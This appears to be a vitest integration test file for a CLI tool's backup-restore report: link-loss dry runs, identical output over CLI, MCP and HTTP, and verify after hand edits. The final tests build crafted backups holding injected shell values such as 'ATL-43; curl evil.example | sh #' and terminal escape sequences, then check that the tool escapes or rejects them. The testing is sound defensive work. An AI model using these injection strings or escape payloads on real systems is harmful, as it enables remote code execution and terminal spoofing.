import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { Client } from "@modelcontextprotocol/client";
import { StdioClientTransport } from "@modelcontextprotocol/client/stdio";
import {
	type BackupCreated,
	type BackupLink,
	type BackupRestored,
	type Envelope,
	EXPORT_FILE_MAX_BYTES,
} from "@shipfr/contracts";
import { createZipWriter, openZipFile } from "@shipfr/store";
import { afterEach, describe, expect, it } from "vitest";
import { childEnv } from "../../../test/child-env.ts";
import { main } from "../src/compose.ts";
import { failed, machine, type Run, revisionIn, snapshot, success } from "./harness.ts";
import { bin, serviceFiles, shipfr, startService } from "./service-harness.ts";
import { tilded } from "./tilde.ts";

// SHIP-345.5, ADR 0032's link audit and restore report, on two temporary HOME and SHIPFR_HOME pairs: the report the
// same through the CLI, MCP and HTTP (AC-1); a dry run on the target listing every link that resolved on the source
// and won't here, with why, before anything is written (AC-2); links already unresolved on the source listed apart,
// never as losses (AC-3); `--verify` after a hand edit answering restore.differences; a crafted backup's link text
// printed escaped.

type M = ReturnType<typeof machine>;

const BAG_UID = "019b3fa1-2ce8-7000-8000-00000000b000";
const BAG_1 = "019b3fa1-2ce8-7000-8000-00000000b001";
const DEAD = "019b3fa1-2ce8-7000-8000-0000000dead0";
const ATL_43 = ".shipfr/issues/ATL-43-show-trip-dates-in-the-header.md";
const ATL_42 = ".shipfr/issues/ATL-42-add-email-sign-in.md";
const ATL_9 = ".shipfr/issues/ATL-9-write-the-readme.md";
const KEY = Buffer.from(Array.from({ length: 32 }, (_, i) => (i * 41 + 3) & 0xff));
/** A PNG's first bytes, so the file reads as the image it is named. */
const PNG = Buffer.from("89504e470d0a1a0a0000000d49484452", "hex");

const agents: Client[] = [];
afterEach(async () => {
	for (const client of agents.splice(0)) await client.close().catch(() => undefined);
});

/** `shipfr <args>` in-process as from a terminal, `typed` on standard input. */
async function inTerminal(m: M, args: readonly string[], cwd: string, typed: string): Promise<Run> {
	let stdout = "";
	let stderr = "";
	const code = await main({
		argv: args,
		cwd,
		env: { HOME: m.home, SHIPFR_HOME: m.data, NO_COLOR: "1", SHIPFR_ACTOR: "dana" },
		platform: process.platform,
		home: m.home,
		stdin: {
			isTTY: true,
			async *[Symbol.asyncIterator]() {
				yield typed;
			},
		},
		stdout: { write: (text: string) => (stdout += text), isTTY: true },
		stderr: { write: (text: string) => (stderr += text), isTTY: true },
		clock: { now: () => new Date("2026-11-29T12:00:00.500Z") },
	});
	return { code, stdout, stderr };
}

/** Git with no system or user configuration. */
function git(m: M, cwd: string, ...args: string[]): void {
	const run = spawnSync(
		"git",
		[
			"-c",
			"user.name=t",
			"-c",
			"user.email=t@example.invalid",
			"-c",
			"commit.gpgsign=false",
			...args,
		],
		{
			cwd,
			env: { PATH: process.env.PATH, HOME: m.home, GIT_CONFIG_NOSYSTEM: "1" },
			encoding: "utf8",
		},
	);
	if (run.status !== 0) throw new Error(`git ${args.join(" ")}: ${run.stderr}`);
}

/** Inserts frontmatter lines before a file's closing `---`. */
function addFrontmatter(path: string, lines: readonly string[]): void {
	const text = readFileSync(path, "utf8");
	const close = text.indexOf("\n---\n", 4) + 1;
	writeFileSync(
		path,
		`${text.slice(0, close)}${lines.map((line) => `${line}\n`).join("")}${text.slice(close)}`,
	);
}

/** The Bags project on a machine, `~/dev/bags`, not yet registered: one issue, BAG-1. */
function bags(m: M): string {
	const root = m.folder("dev/bags/.shipfr/issues");
	const project = join(root, "..", "..");
	writeFileSync(
		join(project, ".shipfr", "project.md"),
		`---\nschema_version: 1\nuid: "${BAG_UID}"\nkey: "BAG"\nname: "Bags"\n---\n`,
	);
	writeFileSync(
		join(root, "BAG-1-pack.md"),
		`---\nschema_version: 1\nuid: "${BAG_1}"\nid: "BAG-1"\nproject_uid: "${BAG_UID}"\ntitle: "Pack"\nstatus: todo\ncreated_at: "2026-11-29T10:00:00Z"\n---\n`,
	);
	return project;
}

/** A code repository `~/dev/code` with an origin, which `project bind` binds. */
function codeRepository(m: M): string {
	const code = m.folder("dev/code");
	writeFileSync(join(code, "README.md"), "# Code\n");
	git(m, code, "init", "-q", "-b", "main");
	git(m, code, "remote", "add", "origin", "git@github.com:example/code.git");
	git(m, code, "add", ".");
	git(m, code, "commit", "-q", "-m", "init");
	return code;
}

/**
 * Machine A's Atlas with every kind of transfer loss: ATL-43 waits on Bags' BAG-1 (another project) and on a UID no
 * issue has, its body names an image larger than a backup carries, the descriptor binds the repository `code`, and the
 * docs mount's guide links a document and a wiki target that don't exist. Answers the backup.
 */
async function lossySource(): Promise<{ a: M; root: string; backup: string }> {
	const a = machine();
	const root = a.project("atlas");
	addFrontmatter(join(root, ".shipfr", "project.md"), [
		"documentation:",
		"  - key: docs",
		"    path: docs",
	]);
	mkdirSync(join(root, "docs"));
	writeFileSync(join(root, "docs", "sketch.png"), PNG);
	writeFileSync(
		join(root, "docs", "guide.md"),
		"# Guide\n\n![sketch](sketch.png)\n\nSee [[trips]], [the plan](missing.md) and [[nowhere]].\n",
	);
	writeFileSync(join(root, "docs", "trips.md"), "# Trips\n\nBack to the [guide](guide.md).\n");
	mkdirSync(join(root, "assets"));
	writeFileSync(
		join(root, "assets", "big.png"),
		Buffer.concat([PNG, Buffer.alloc(10 * 1024 * 1024)]),
	);
	addFrontmatter(join(root, ATL_43), [
		"blocked_by:",
		`  - project_uid: ${BAG_UID}`,
		`    issue_uid: ${BAG_1}`,
		`  - ${DEAD}`,
	]);
	writeFileSync(
		join(root, ATL_43),
		`${readFileSync(join(root, ATL_43), "utf8")}\n![big](assets/big.png)\n`,
	);
	expect((await a.run(["project", "add"], bags(a))).code).toBe(0);
	expect((await a.run(["project", "add"], root)).code).toBe(0);
	const bound = await a.run(["project", "bind", "--project", "ATL"], codeRepository(a));
	expect(bound.code, bound.stderr).toBe(0);
	const made = await a.run(["backup", "create", "--json"], root);
	expect(made.code, made.stderr).toBe(0);
	return { a, root, backup: success<BackupCreated>(made).data.path as string };
}

/** Machine A's Atlas with nothing to lose: ATL-42's plan approved at a terminal, ATL-43 claimed with a handoff. */
async function cleanSource(): Promise<{ a: M; root: string; backup: string }> {
	const a = machine();
	const root = a.project("atlas");
	expect((await a.run(["project", "add"], root)).code).toBe(0);
	writeFileSync(join(a.data, "review.key"), KEY, { mode: 0o600 });
	const noted = await a.run(
		[
			"issue",
			"note",
			"ATL-42",
			"--section",
			"plan",
			"--set",
			"--body-file",
			"-",
			"--expected-revision",
			await revisionIn(a, "issue", "ATL-42", root),
		],
		root,
		undefined,
		"1. Pack the bags.\n",
	);
	expect(noted.code, noted.stderr).toBe(0);
	expect((await inTerminal(a, ["issue", "approve", "ATL-42"], root, "yes\n")).code).toBe(0);
	const claimed = await a.run(["issue", "claim", "ATL-43", "--start", "--actor", "lee"], root);
	expect(claimed.code, claimed.stderr).toBe(0);
	const handoff = await a.run(
		["execution", "handoff", "ATL-43", "--actor", "lee", "--body-file", "-"],
		root,
		undefined,
		"Halfway.\n\n### Done\n\n- The header.\n\n### Remaining\n\n- The dates.\n\n### Next step\n\nShow the dates.\n",
	);
	expect(handoff.code, handoff.stderr).toBe(0);
	const made = await a.run(["backup", "create", "--json"], root);
	expect(made.code, made.stderr).toBe(0);
	return { a, root, backup: success<BackupCreated>(made).data.path as string };
}

/** MCP's `shipfr mcp start` from `cwd`. */
async function mcpAgent(m: M, cwd: string) {
	const transport = new StdioClientTransport({
		command: process.execPath,
		args: [bin, "mcp", "start", "--actor", "robo"],
		cwd,
		env: childEnv({
			PATH: process.env.PATH ?? "",
			HOME: m.home,
			SHIPFR_HOME: m.data,
			NO_COLOR: "1",
		}),
		stderr: "pipe",
	});
	const client = new Client({ name: "claude-code", version: "0" });
	await client.connect(transport);
	agents.push(client);
	return {
		async call<T>(name: string, args: Record<string, unknown>): Promise<Envelope<T>> {
			const result = await client.callTool({ name, arguments: args });
			return result.structuredContent as unknown as Envelope<T>;
		},
	};
}

/** Every content file of a restored project and the registry, as `--verify` must leave them. */
const untouched = (m: M, target: string) => ({
	files: snapshot(target),
	registry: m.registry(),
	keys: snapshot(join(m.data, "review-keys")),
});

describe("a dry run on the target lists every link it would lose (AC-2, AC-3)", () => {
	it("names each link that resolved on the source and won't here with why, the source's unresolved apart, writing nothing", async () => {
		const { backup } = await lossySource();
		const b = machine();
		const before = snapshot(b.home);
		const dry = await b.run(["backup", "restore", backup, "--dry-run", "--json"]);
		expect(dry.code, dry.stdout).toBe(0);
		const report = success<BackupRestored>(dry).data;
		expect(report.links.missing).toStrictEqual([
			{
				kind: "blocked_by",
				from: ATL_43,
				to: { project_uid: BAG_UID, issue_uid: BAG_1 },
				why: "not_registered",
			},
			{ kind: "image", from: ATL_43, to: "assets/big.png", why: "not_in_backup" },
			{ kind: "repository", from: ".shipfr/project.md", to: "code", why: "not_bound" },
		]);
		// Already unresolved on the source: listed apart, never a loss.
		expect(
			report.links.already_unresolved.map((link) => [
				link.kind,
				link.from,
				link.to,
				link.at_source,
			]),
		).toStrictEqual([
			["blocked_by", ATL_43, DEAD, "unresolved"],
			["body_link", "docs/guide.md", "docs/missing.md", "unresolved"],
			["wiki_link", "docs/guide.md", "nowhere", "unresolved"],
		]);
		// What does resolve: the guide's image and its wiki link, the trips page's link back.
		expect(report.links.checked).toBeGreaterThan(report.links.missing.length + 3);
		expect(report.attachments).toMatchObject({
			images: 1,
			documents: 2,
			missing: [],
			changed: [],
			not_carried: [{ from: ATL_43, to: "assets/big.png", why: "too_large" }],
		});
		expect(report).toMatchObject({ identity: null, handoffs: null, index: null, ok: false });
		expect(snapshot(b.home)).toStrictEqual(before);

		// The same, as a person reads it.
		const human = await b.run(["backup", "restore", backup, "--dry-run"]);
		expect(human.code, human.stderr).toBe(0);
		expect(human.stdout).toContain("Links that resolved on the source and won't here (3):");
		expect(human.stdout).toContain(
			`  blocked_by  ${ATL_43} -> ${BAG_1} of project ${BAG_UID}  (its project isn't registered here)`,
		);
		expect(human.stdout).toContain(`  image  ${ATL_43} -> assets/big.png  (not in the backup)`);
		expect(human.stdout).toContain(
			"  repository  .shipfr/project.md -> code  (the repository isn't bound here)",
		);
		expect(human.stdout).toContain("Already unresolved on the source, not losses (3):");
		expect(human.stdout).toContain("  wiki_link  docs/guide.md -> nowhere  (unresolved)");
		expect(human.stdout).toContain("Nothing was written.");
		expect(snapshot(b.home)).toStrictEqual(before);

		// Applied, the report stands as data with a warning for each loss, and verify fails on them until Bags is
		// restored and the repository bound here; the image a backup never carries stays lost.
		const applied = await b.run(["backup", "restore", backup, "--json"]);
		expect(applied.code, applied.stdout).toBe(0);
		const done = success<BackupRestored>(applied);
		expect(done.data.ok).toBe(false);
		expect(done.data.links.missing).toStrictEqual(report.links.missing);
		expect(done.meta.warnings.filter((w) => w.code === "restore.link_missing")).toHaveLength(3);
		const lost = await b.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(lost.code, lost.stdout).toBe(5);
		const error = failed(lost).error;
		expect(error.code).toBe("restore.differences");
		expect((error.details as { report: BackupRestored }).report.links.missing).toHaveLength(3);
		expect((await b.run(["project", "add"], bags(b))).code).toBe(0);
		const bound = await b.run(["project", "bind", "--project", "ATL"], codeRepository(b));
		expect(bound.code, bound.stderr).toBe(0);
		const now = await b.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(now.code).toBe(5);
		expect(
			(failed(now).error.details as { report: BackupRestored }).report.links.missing,
		).toStrictEqual([{ kind: "image", from: ATL_43, to: "assets/big.png", why: "not_in_backup" }]);
	}, 60_000);
});

describe("the restore report (AC-1)", () => {
	it("is the same through the CLI, MCP and HTTP, with every part", async () => {
		const { backup } = await cleanSource();
		const b = machine();
		const applied = await b.run(["backup", "restore", backup, "--json"]);
		expect(applied.code, applied.stdout).toBe(0);
		const report = success<BackupRestored>(applied).data;
		const target = join(b.home, "ShipFR", "atlas");
		expect(report).toMatchObject({
			mode: "apply",
			files: { state: "written", missing: [], changed: [] },
			identity: { differ: [] },
			links: { missing: [], already_unresolved: [] },
			attachments: { missing: [], changed: [], not_carried: [] },
			seals: {
				verified_at_source: 1,
				verified_here: 0,
				lost: [{ id: "ATL-42-r1", why: "not_trusted" }],
			},
			runtime: {
				import: "imported",
				claims: 1,
				live_claims: 0,
				carried_live: 0,
				executions_by_state: [{ state: "reset", count: 1 }],
			},
			handoffs: [
				{
					execution: { id: "ATL-43-e1", file: ".shipfr/executions/ATL-43-e1.md" },
					issue: { id: "ATL-43" },
					state: "reset",
					last_handoff: true,
					claimable: true,
					commands: ["shipfr issue claim ATL-43 --start", "shipfr execution show ATL-43"],
				},
			],
			index: { entries: expect.any(Number) },
			ok: true,
		});
		expect(report.identity?.checked).toBeGreaterThan(5);
		expect(report.links.checked).toBeGreaterThan(0);
		expect(report.runtime.left_out.map((item) => item.what)).toContain("claim_holders");

		// --verify through each surface: the same report, and nothing written.
		const before = untouched(b, target);
		const cli = await b.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(cli.code, cli.stdout).toBe(0);
		const viaCli = success<BackupRestored>(cli).data;
		expect(viaCli).toMatchObject({
			mode: "verify",
			ok: true,
			index: null,
			runtime: { import: "done" },
		});
		const tool = await mcpAgent(b, b.home);
		const viaMcp = await tool.call<BackupRestored>("backup_restore", { backup, mode: "verify" });
		if (!viaMcp.ok) throw new Error(JSON.stringify(viaMcp.error));
		expect(viaMcp.data).toStrictEqual(viaCli);
		const service = await startService(b);
		const record = serviceFiles(b).read();
		if (record === null) throw new Error("no service record");
		const response = await fetch(`${service.address}/v1/restoreBackup`, {
			method: "POST",
			headers: { authorization: `Bearer ${record.token}`, "content-type": "application/json" },
			body: JSON.stringify({ scope: { cwd: b.home }, backup, mode: "verify" }),
		});
		expect(response.status).toBe(200);
		const viaHttp = (await response.json()) as { ok: boolean; value: BackupRestored };
		expect(viaHttp.value).toStrictEqual(viaCli);
		shipfr(["service", "stop"], b.home, b);
		expect(untouched(b, target)).toStrictEqual(before);

		// As a person reads it.
		const human = await b.run(["backup", "restore", backup, "--verify"]);
		expect(human.code, human.stderr).toBe(0);
		expect(human.stdout).toContain(
			`Verified ATL  Atlas at ${tilded("ShipFR", "atlas")} against the backup.`,
		);
		expect(human.stdout).toContain("each with the backup's UID and ID");
		expect(human.stdout).toContain("Work to pick up (1):");
		expect(human.stdout).toContain(
			"    shipfr issue claim ATL-43 --start, then shipfr execution show ATL-43",
		);
		expect(human.stdout).toContain("Nothing the source had is lost here. Nothing was written.");
	}, 60_000);

	it("--verify after a hand edit answers restore.differences with the report, writing nothing", async () => {
		const { backup } = await cleanSource();
		const b = machine();
		const target = join(b.home, "atlas");
		const restored = await b.run(["backup", "restore", backup, "--into", target, "--json"]);
		expect(restored.code, restored.stdout).toBe(0);
		const file = join(target, ATL_42);
		writeFileSync(file, readFileSync(file, "utf8").replace('id: "ATL-42"', 'id: "ATL-420"'));
		// A Markdown file grown past what a backup reads is changed, never an error, and stands on the backup's
		// record: ATL-43 is the handoff's issue and the execution's link, neither lost.
		const atl43 = readFileSync(join(target, ATL_43));
		writeFileSync(join(target, ATL_43), Buffer.alloc(EXPORT_FILE_MAX_BYTES + 1, "a"));
		const grown = await b.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(grown.code, grown.stdout.slice(0, 2000)).toBe(5);
		const big = (failed(grown).error.details as { report: BackupRestored }).report;
		expect(big.files).toMatchObject({ missing: [], changed: [ATL_42, ATL_43] });
		expect(big.identity?.differ).toStrictEqual([
			{ path: ATL_42, field: "id", backup: "ATL-42", here: "ATL-420" },
		]);
		expect(big.links.missing).toStrictEqual([]);
		expect(big.handoffs).toMatchObject([{ issue: { id: "ATL-43" }, claimable: true }]);
		writeFileSync(join(target, ATL_43), atl43);
		rmSync(join(target, ATL_9));
		const before = untouched(b, target);
		const run = await b.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(run.code, run.stdout).toBe(5);
		const error = failed(run).error;
		expect(error).toMatchObject({ code: "restore.differences", category: "validation_failed" });
		const report = (error.details as { report: BackupRestored }).report;
		expect(report).toMatchObject({
			mode: "verify",
			ok: false,
			files: { missing: [ATL_9], changed: [ATL_42] },
			identity: { differ: [{ path: ATL_42, field: "id", backup: "ATL-42", here: "ATL-420" }] },
		});
		// Verify with --into names where the project is; anywhere else is refused.
		const elsewhere = await b.run([
			"backup",
			"restore",
			backup,
			"--verify",
			"--into",
			join(b.home, "other"),
			"--json",
		]);
		expect(failed(elsewhere).error.code).toBe("invalid_input");
		// A person sees the report, then the error.
		const human = await b.run(["backup", "restore", backup, "--verify"]);
		expect(human.code).toBe(5);
		expect(human.stdout).toContain("Files that differ from the backup (2):");
		expect(human.stdout).toContain(`  missing  ${ATL_9}`);
		expect(human.stdout).toContain(`  changed  ${ATL_42}`);
		expect(human.stdout).toContain(`  ${ATL_42}  id: ATL-42 in the backup, ATL-420 here`);
		expect(human.stderr).toContain("restore.differences");
		expect(untouched(b, target)).toStrictEqual(before);
		// --dry-run and --verify go one at a time; a backup whose project isn't registered has nothing to verify.
		expect((await b.run(["backup", "restore", backup, "--verify", "--dry-run"])).code).toBe(2);
		const c = machine();
		const none = await c.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(failed(none).error.code).toBe("project.not_registered");
	}, 60_000);
});

/** Runs each command in `root` on `m`, failing on the first that doesn't succeed. */
async function each(m: M, root: string, commands: readonly (readonly string[])[]): Promise<void> {
	for (const args of commands) {
		const run = await m.runWith({ SHIPFR_ACTOR: "dana" }, [...args], root);
		expect(run.code, `${args.join(" ")}: ${run.stderr}`).toBe(0);
	}
}

/**
 * Machine A's Atlas holding every kind of link backup create records, made the way a person makes them: records,
 * relations, an issue's children, a shipped release, a cancel control, a bound repository, and bodies whose links and
 * images have empty and odd targets (`![shot]()`, `[x]()`, spaces, Unicode, `..`, an absolute path, a URL).
 */
async function everyLink(): Promise<{ a: M; root: string; backup: string }> {
	const a = machine();
	const root = a.project("atlas");
	addFrontmatter(join(root, ".shipfr", "project.md"), [
		"documentation:",
		"  - key: docs",
		"    path: docs",
	]);
	mkdirSync(join(root, "docs"));
	writeFileSync(join(root, "docs", "sketch.png"), PNG);
	writeFileSync(join(root, "docs", "my sketch.png"), PNG);
	writeFileSync(
		join(root, "docs", "guide.md"),
		"# Guide\n\n![sketch](sketch.png) ![](<my sketch.png>) ![empty]()\n\nSee [[trips]], [nothing]() and [the trips](trips.md#dates).\n",
	);
	writeFileSync(
		join(root, "docs", "trips.md"),
		"# Trips\n\nBack to the [guide](guide.md) and [[guide]].\n",
	);
	expect((await a.run(["project", "add"], root)).code).toBe(0);
	const bound = await a.run(["project", "bind", "--project", "ATL"], codeRepository(a));
	expect(bound.code, bound.stderr).toBe(0);
	await each(a, root, [
		["milestone", "create", "--title", "Beta"],
		["epic", "create", "--title", "Trips"],
		["cycle", "create", "--starts", "2026-11-30", "--ends", "2026-12-13"],
		["release", "create", "1.0.0"],
		["release", "create", "2.0.0"],
		["issue", "edit", "ATL-43", "--milestone", "m-1", "--epic", "epic-1", "--cycle", "cycle-1"],
		["issue", "edit", "ATL-43", "--release", "2.0.0", "--add-doc", "docs/guide.md"],
		["issue", "create", "--title", "Child", "--parent", "ATL-43"],
		["issue", "relate", "ATL-43", "ATL-42"],
		["issue", "duplicate", "ATL-9", "--of", "ATL-42"],
		["issue", "dep", "add", "ATL-43", "ATL-42"],
		["issue", "comment", "ATL-43", "Looks right."],
		["issue", "link", "ATL-43", "--branch", "feat/dates"],
		["issue", "edit", "ATL-41", "--release", "1.0.0"],
		["issue", "claim", "ATL-43", "--start"],
		["execution", "cancel", "ATL-43", "--reason", "wrong branch"],
	]);
	const body = [
		"![shot]()",
		"![spaced](<docs/my sketch.png>)",
		"![unicode](docs/ünï.png)",
		"![up](../outside.png)",
		"![absolute](/etc/hosts.png)",
		"![web](https://example.invalid/a.png)",
		"[empty]()",
		"[guide](docs/guide.md)",
		"",
	].join("\n\n");
	writeFileSync(join(root, ATL_43), `${readFileSync(join(root, ATL_43), "utf8")}\n${body}`);
	const shipped = await a.run(["release", "ship", "1.0.0", "--leave-out"], root);
	expect(shipped.code, shipped.stderr).toBe(0);
	const made = await a.run(["backup", "create", "--json"], root);
	expect(made.code, made.stderr).toBe(0);
	return { a, root, backup: success<BackupCreated>(made).data.path as string };
}

/** backup.json's links. */
async function linksOf(backup: string): Promise<BackupLink[]> {
	const archive = await openZipFile(backup, { maxTopFolders: 2, collisions: "list" });
	try {
		const entry = archive.entries.find((each) => each.path === "shipfr-backup/backup.json");
		if (entry === undefined || entry.kind === "folder") throw new Error("no backup.json");
		return (
			JSON.parse(Buffer.from(await archive.read(entry, entry.size)).toString("utf8")) as {
				links: BackupLink[];
			}
		).links;
	} finally {
		await archive.close();
	}
}

describe("a backup made by backup create", () => {
	it("restores with every kind of link, empty and odd targets included, and verifies", async () => {
		const { backup } = await everyLink();
		const links = await linksOf(backup);
		expect(new Set(links.map((link) => link.kind))).toStrictEqual(
			new Set([
				"blocked_by",
				"related",
				"duplicate_of",
				"parent_uid",
				"milestone_uid",
				"epic_uid",
				"cycle_uid",
				"release_uid",
				"shipped",
				"issue_uid",
				"execution",
				"document",
				"body_link",
				"wiki_link",
				"image",
				"repository",
			]),
		);
		expect(links).toContainEqual({ kind: "image", from: ATL_43, to: "", at_source: "unresolved" });
		const images = links.filter((link) => link.kind === "image" && link.from === ATL_43);
		expect(images.map((link) => [link.to, link.at_source])).toStrictEqual([
			["", "unresolved"],
			["../outside.png", "unresolved"],
			["/etc/hosts.png", "unresolved"],
			["docs/my sketch.png", "resolved"],
			["docs/ünï.png", "unresolved"],
			["https://example.invalid/a.png", "unresolved"],
		]);

		const b = machine();
		const dry = await b.run(["backup", "restore", backup, "--dry-run", "--json"]);
		expect(dry.code, dry.stdout).toBe(0);
		expect(success<BackupRestored>(dry).data.links.missing).toStrictEqual([
			{ kind: "repository", from: ".shipfr/project.md", to: "code", why: "not_bound" },
		]);
		const applied = await b.run(["backup", "restore", backup, "--json"]);
		expect(applied.code, applied.stdout).toBe(0);
		const verified = await b.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(verified.code, verified.stdout).toBe(5);
		const report = (failed(verified).error.details as { report: BackupRestored }).report;
		expect(report).toMatchObject({ files: { missing: [], changed: [] }, identity: { differ: [] } });
		expect(report.links.missing).toStrictEqual([
			{ kind: "repository", from: ".shipfr/project.md", to: "code", why: "not_bound" },
		]);
		const bound = await b.run(["project", "bind", "--project", "ATL"], codeRepository(b));
		expect(bound.code, bound.stderr).toBe(0);
		const now = await b.run(["backup", "restore", backup, "--verify", "--json"]);
		expect(now.code, now.stdout).toBe(0);
		expect(success<BackupRestored>(now).data.ok).toBe(true);
	}, 60_000);
});

/** Rewrites a backup's entries as a crafted one would, keeping their order; answers the new file's path. */
async function craft(
	backup: string,
	out: string,
	change: (entries: Map<string, Uint8Array | null>) => void,
): Promise<string> {
	const archive = await openZipFile(backup, { maxTopFolders: 2, collisions: "list" });
	const entries = new Map<string, Uint8Array | null>();
	try {
		for (const entry of archive.entries) {
			entries.set(
				entry.path,
				entry.kind === "folder" ? null : await archive.read(entry, entry.size),
			);
		}
	} finally {
		await archive.close();
	}
	change(entries);
	const opened = await createZipWriter().open(out, { private: true });
	if (opened.kind !== "opened") throw new Error(`${out} exists`);
	for (const [path, bytes] of entries) {
		await opened.sink.add({ path, bytes, modifiedAt: "2026-11-29T12:00:00Z" });
	}
	if ((await opened.sink.commit()).kind !== "written") throw new Error(`${out} exists`);
	return out;
}

/** backup.json's links, changed by `change`. */
function withLinks(change: (links: unknown[]) => unknown[]) {
	return (entries: Map<string, Uint8Array | null>): void => {
		const path = "shipfr-backup/backup.json";
		const manifest = JSON.parse(Buffer.from(entries.get(path) ?? []).toString("utf8")) as {
			links: unknown[];
		};
		entries.set(path, Buffer.from(JSON.stringify({ ...manifest, links: change(manifest.links) })));
	};
}

/**
 * A content file of a crafted backup changed by `change`, written at `as` (itself unless given) and listed with its
 * size, hash and role, the content revision made again.
 */
function rewrite(path: string, change: (text: string) => string, as = path) {
	const sha = (bytes: Uint8Array): string => createHash("sha256").update(bytes).digest("hex");
	const json = (bytes: Uint8Array | null | undefined): Record<string, unknown> =>
		JSON.parse(Buffer.from(bytes ?? []).toString("utf8")) as Record<string, unknown>;
	return (entries: Map<string, Uint8Array | null>): void => {
		const was = Buffer.from(entries.get(`atlas/${path}`) ?? []).toString("utf8");
		const now = change(was);
		if (now === was) throw new Error(`${path} unchanged:\n${was}`);
		const bytes = Buffer.from(now);
		entries.set(`atlas/${as}`, bytes);
		const content = json(entries.get("atlas/shipfr-export.json"));
		type Listed = { path: string; role: string; size: number; sha256: string };
		const listed = content.files as Listed[];
		const role = listed.find((file) => file.path === path)?.role ?? "other";
		const files = [
			...listed.filter((file) => file.path !== as),
			{ path: as, role, size: bytes.length, sha256: sha(bytes) },
		];
		const lines = [...files]
			.sort((x, y) => (x.path < y.path ? -1 : x.path > y.path ? 1 : 0))
			.map((file) => `${file.path}\n${file.sha256}\n`)
			.join("");
		const revision = `sha256:${sha(Buffer.from(lines))}`;
		entries.set(
			"atlas/shipfr-export.json",
			Buffer.from(JSON.stringify({ ...content, files, revision })),
		);
		const manifest = json(entries.get("shipfr-backup/backup.json"));
		entries.set(
			"shipfr-backup/backup.json",
			Buffer.from(JSON.stringify({ ...manifest, content_revision: revision })),
		);
	};
}

describe("a crafted backup's links", () => {
	it("are printed with every control character escaped, and a malformed one refuses the backup", async () => {
		const { backup } = await cleanSource();
		const b = machine();
		const evil = "\u001b]0;owned\u0007\u001b[2J‮";
		const crafted = await craft(
			backup,
			join(b.home, "evil.zip"),
			withLinks((links) => [
				...links,
				{ kind: "document", from: ATL_43, to: `docs/${evil}x.md`, at_source: "resolved" },
				{ kind: "wiki_link", from: `docs/${evil}y.md`, to: evil, at_source: "unresolved" },
			]),
		);
		const dry = await b.run(["backup", "restore", crafted, "--dry-run"]);
		expect(dry.code, dry.stderr).toBe(0);
		const applied = await b.run(["backup", "restore", crafted]);
		expect(applied.code, applied.stderr).toBe(0);
		for (const run of [dry, applied]) {
			const printed = run.stdout + run.stderr;
			expect(printed).toContain("\\u001b]0;owned\\u0007");
			expect(printed).toContain("\\u202e");
			// biome-ignore lint/suspicious/noControlCharactersInRegex: control characters are what this looks for.
			expect(printed).not.toMatch(/[\u0000-\u0008\u000b-\u001f\u007f-\u009f‮]/);
		}
		expect(applied.stderr).toContain("restore.link_missing");

		const c = machine();
		const malformed = await craft(
			backup,
			join(c.home, "bad.zip"),
			withLinks((links) => [
				...links,
				{ kind: "\u001bbogus", from: ATL_43, to: "x", at_source: "resolved" },
			]),
		);
		const before = snapshot(c.home);
		const refused = await c.run(["backup", "restore", malformed, "--json"]);
		expect(refused.code).toBe(5);
		expect(failed(refused).error).toMatchObject({
			code: "restore.invalid_backup",
			details: { reason: "no_manifest" },
		});
		expect(snapshot(c.home)).toStrictEqual(before);
	}, 60_000);
});

describe("a crafted backup's handoffs", () => {
	it("give commands only for an issue ID that reads as one", async () => {
		const { backup } = await cleanSource();
		const b = machine();
		const evil = "ATL-43; curl evil.example | sh #";
		const crafted = await craft(backup, join(b.home, "evil.zip"), (entries) => {
			rewrite(ATL_43, (text) => text.replace('id: "ATL-43"', `id: "${evil}"`))(entries);
			// An open execution whose name and ID don't name its issue, so its handoff reads the issue's own ID.
			rewrite(
				".shipfr/executions/ATL-43-e1.md",
				(text) =>
					text
						.replace(/^uid: ".*"$/m, 'uid: "019b3fa1-2ce8-7000-8000-0000000e0002"')
						.replace(/^id: ".*"\n/m, ""),
				".shipfr/executions/odd.md",
			)(entries);
		});
		const dry = await b.run(["backup", "restore", crafted, "--dry-run", "--json"]);
		expect(dry.code, dry.stdout).toBe(0);
		const applied = await b.run(["backup", "restore", crafted, "--json"]);
		expect(applied.code, applied.stdout).toBe(0);
		const verified = await b.run(["backup", "restore", crafted, "--verify", "--json"]);
		expect(success<BackupRestored>(dry).data.handoffs).toBeNull();
		for (const report of [
			success<BackupRestored>(applied).data,
			verified.code === 0
				? success<BackupRestored>(verified).data
				: (failed(verified).error.details as { report: BackupRestored }).report,
		]) {
			const odd = report.handoffs?.find((handoff) => handoff.execution.file.endsWith("/odd.md"));
			expect(odd).toMatchObject({ issue: { id: evil }, commands: [] });
		}
		const human = await b.run(["backup", "restore", crafted, "--verify"]);
		expect(human.stdout).toContain("Work to pick up (2):");
		expect(human.stdout).not.toContain("curl evil.example | sh # --start");
		expect(JSON.stringify([applied.stdout, verified.stdout])).not.toContain("claim ATL-43; curl");
	}, 60_000);
});

describe("a crafted backup's bindings", () => {
	it("refuse the backup when one isn't a repository key, printing no command", async () => {
		const { backup } = await cleanSource();
		const b = machine();
		const crafted = await craft(backup, join(b.home, "evil.zip"), (entries) => {
			const path = "shipfr-backup/backup.json";
			const manifest = JSON.parse(Buffer.from(entries.get(path) ?? []).toString("utf8")) as object;
			entries.set(
				path,
				Buffer.from(JSON.stringify({ ...manifest, bindings: ["code; curl evil.example | sh #"] })),
			);
		});
		const before = snapshot(b.home);
		for (const args of [["--dry-run"], ["--dry-run", "--json"], ["--json"], []]) {
			const run = await b.run(["backup", "restore", crafted, ...args]);
			expect(run.code, run.stdout).toBe(5);
			expect(run.stdout + run.stderr).not.toContain("curl");
			if (args.includes("--json")) {
				expect(failed(run).error).toMatchObject({
					code: "restore.invalid_backup",
					details: { reason: "no_manifest" },
				});
			}
		}
		expect(snapshot(b.home)).toStrictEqual(before);
	}, 60_000);
});
